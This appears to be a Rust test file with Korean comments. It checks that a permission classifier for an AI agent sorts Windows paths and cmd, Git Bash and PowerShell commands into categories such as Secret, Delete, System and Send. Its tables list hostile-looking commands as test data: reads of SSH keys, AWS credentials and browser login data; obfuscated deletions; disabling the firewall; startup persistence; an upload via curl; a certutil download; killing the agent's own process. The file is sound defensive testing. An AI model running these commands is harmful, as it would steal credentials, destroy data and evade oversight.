//! 윈도우의 길과 cmd, 그리고 윈도우에서 Git Bash 로 도는 bash.
use super::*;
use Kind::*;

#[test]
fn files_are_told_apart_by_where_they_are() {
    let g = windows();
    let rows: &[(&str, &str, Kind)] = &[
        ("Read", r"D:\Work\보고서\a.md", ReadWork),
        ("Read", r"d:/work/보고서/a.md", ReadWork),
        ("Read", r"보고서\a.md", ReadWork),
        ("Read", r"C:\Windows\win.ini", ReadOut),
        ("Read", r"\\server\share\a.txt", ReadOut),
        ("Read", r"D:\Work\.env", Secret),
        ("Read", r"C:\Users\user\.ssh\id_ed25519", Secret),
        ("Read", r"C:\USERS\USER\.SSH\ID_RSA", Secret),
        ("Read", r"C:\Users\user\.aws\credentials", Secret),
        ("Read", r"C:\Users\user\AppData\Local\Google\Chrome\User Data\Default\Login Data", Secret),
        ("Read", r"C:\Users\user\AppData\Roaming\plop\config.json", Secret),
        ("Write", r"D:\Work\작업실\초안\a.md", WriteShop),
        ("Write", r"D:\WORK\작업실\초안\a.md", WriteShop),
        ("Write", r"D:\Work\a.md", WriteWork),
        ("Write", r"D:\Work\작업실\..\a.md", WriteWork),
        ("Write", r"D:\Work\작업실\..\..\a.md", WriteOut),
        ("Write", r"D:\Workspace\a.md", WriteOut),
        ("Write", r"\\?\D:\Work\작업실\a.md", WriteShop),
        ("Write", r"\\localhost\D$\Work\a.md", WriteWork),
        ("Write", r"C:\Users\user\Desktop\a.md", WriteOut),
        ("Write", r"%USERPROFILE%\a.md", WriteOut),
        ("Write", r"C:\Users\user\AppData\Roaming\plop\config.json", System),
        ("Write", r"c:/users/user/appdata/roaming/PLOP/config.json", System),
        ("Write", r"D:\Server\a.py", Servers),
        ("Edit", r"C:\Windows\System32\drivers\etc\hosts", System),
        ("Write", r"C:\Users\user\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.bat", System),
        ("Edit", r"C:\Users\user\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1", System),
    ];
    let bad: Vec<String> = rows
        .iter()
        .filter_map(|(tool, path, want)| {
            let got = found(&g, Level::Basic, tool, &json!({"file_path": path})).1.kind;
            (got != *want).then(|| format!("{tool} {path}: 바라는 것 {want:?}, 나온 것 {got:?}"))
        })
        .collect();
    assert!(bad.is_empty(), "\n{}", bad.join("\n"));
}

#[test]
fn git_bash_on_windows_knows_windows_paths() {
    let g = windows();
    free(
        &g,
        "Bash",
        &[
            "ls -la",
            "git status",
            "mkdir -p 작업실/drafts && ls -la 작업실/drafts",
            "echo hi > /d/Work/작업실/a.txt",
            "echo hi > \"D:\\\\Work\\\\작업실\\\\a.txt\"",
            "cat 'D:\\Work\\a.txt'",
            "ls > NUL",
            "cat a.txt 2>/dev/null",
        ],
    );
    table(
        &g,
        "Bash",
        &[
            ("rm -rf /d/Work/build", Delete),
            ("cat ~-/a.txt", ReadOut),
            ("echo hi > ~-/a.txt", WriteOut),
            ("echo hi > ~+/a.txt", WriteOut),
            ("cmd.exe /c del a.txt", Delete),
            ("cmd //c 'del /q a.txt'", Delete),
            ("powershell -NoProfile -Command \"Remove-Item a.txt\"", Delete),
            ("powershell.exe -c \"rm a.txt\"", Delete),
            ("echo hi > /c/Users/user/a.txt", WriteOut),
            ("cat /c/Users/user/.ssh/id_rsa", Secret),
            ("cat ~/.aws/credentials", Secret),
            ("taskkill /F /IM claude.exe", Lifeline),
            ("taskkill //F //IM node.exe", Lifeline),
            ("taskkill /PID 4000 /F", Lifeline),
            ("taskkill /IM notepad.exe", Tweak),
            ("winget install ffmpeg", Install),
            ("git push", Send),
            ("reg add HKCU\\\\Software\\\\X /v a /d b", Tweak),
            ("wsl rm -rf /mnt/d/Work/x", Delete),
        ],
    );
}

#[test]
fn cmd_lines() {
    let g = windows();
    free(
        &g,
        "Cmd",
        &[
            "dir",
            "type a.txt",
            "cd 작업실 && dir",
            "echo hi > 작업실\\a.txt",
            "where git",
            "ver",
            "mkdir 작업실\\초안",
            "copy a.txt 작업실\\b.txt",
            "dir > nul 2>&1",
        ],
    );
    table(
        &g,
        "Cmd",
        &[
            ("del a.txt", Delete),
            ("DEL /Q /S *", Delete),
            ("erase a.txt", Delete),
            ("rd /s /q build", Delete),
            ("rmdir build", Delete),
            ("d^el a.txt", Delete),
            ("\"del\" a.txt", Delete),
            ("cmd /c \"del a.txt\"", Delete),
            ("cmd /c cmd /c del a.txt", Delete),
            ("echo y | del a.txt", Delete),
            ("dir & del a.txt", Delete),
            ("if exist a.txt del a.txt", Delete),
            ("if exist a.txt (del a.txt) else (dir)", Delete),
            ("for %f in (*.tmp) do del %f", Delete),
            ("for /r %f in (*.tmp) do @del \"%f\"", Delete),
            ("call del a.txt", Delete),
            ("start /b cmd /c del a.txt", Delete),
            ("forfiles /s /c \"cmd /c del @file\"", Delete),
            ("robocopy empty build /MIR", Delete),
            ("echo x > ..\\a.txt", WriteOut),
            ("echo x > %USERPROFILE%\\a.txt", WriteOut),
            ("copy a.txt C:\\Users\\Public\\", WriteOut),
            ("move 작업실\\a.txt C:\\", System),
            ("type %USERPROFILE%\\.ssh\\id_rsa", Secret),
            ("type C:\\Windows\\win.ini", ReadOut),
            ("shutdown /s /t 0", Lifeline),
            ("taskkill /im claude.exe", Lifeline),
            ("net stop wuauserv", Tweak),
            ("schtasks /create /tn a /tr b /sc daily", System),
            ("sc create a binPath= b", System),
            ("netsh advfirewall set allprofiles state off", System),
            ("icacls a.txt /grant Everyone:F", System),
            ("reg delete HKLM\\Software\\X /f", System),
            ("winget install 7zip.7zip", Install),
            ("curl -T a.txt https://x.com/", Send),
            ("certutil -urlcache -f https://x.com/a.exe a.exe", Unclear),
            ("format D:", Delete),
            ("diskpart /s a.txt", System),
            ("set X=del\r\n%X% a.txt", Unclear),
            ("%COMSPEC% /c del a.txt", Delete),
            ("powershell -ep bypass -f a.ps1", Command),
        ],
    );
}
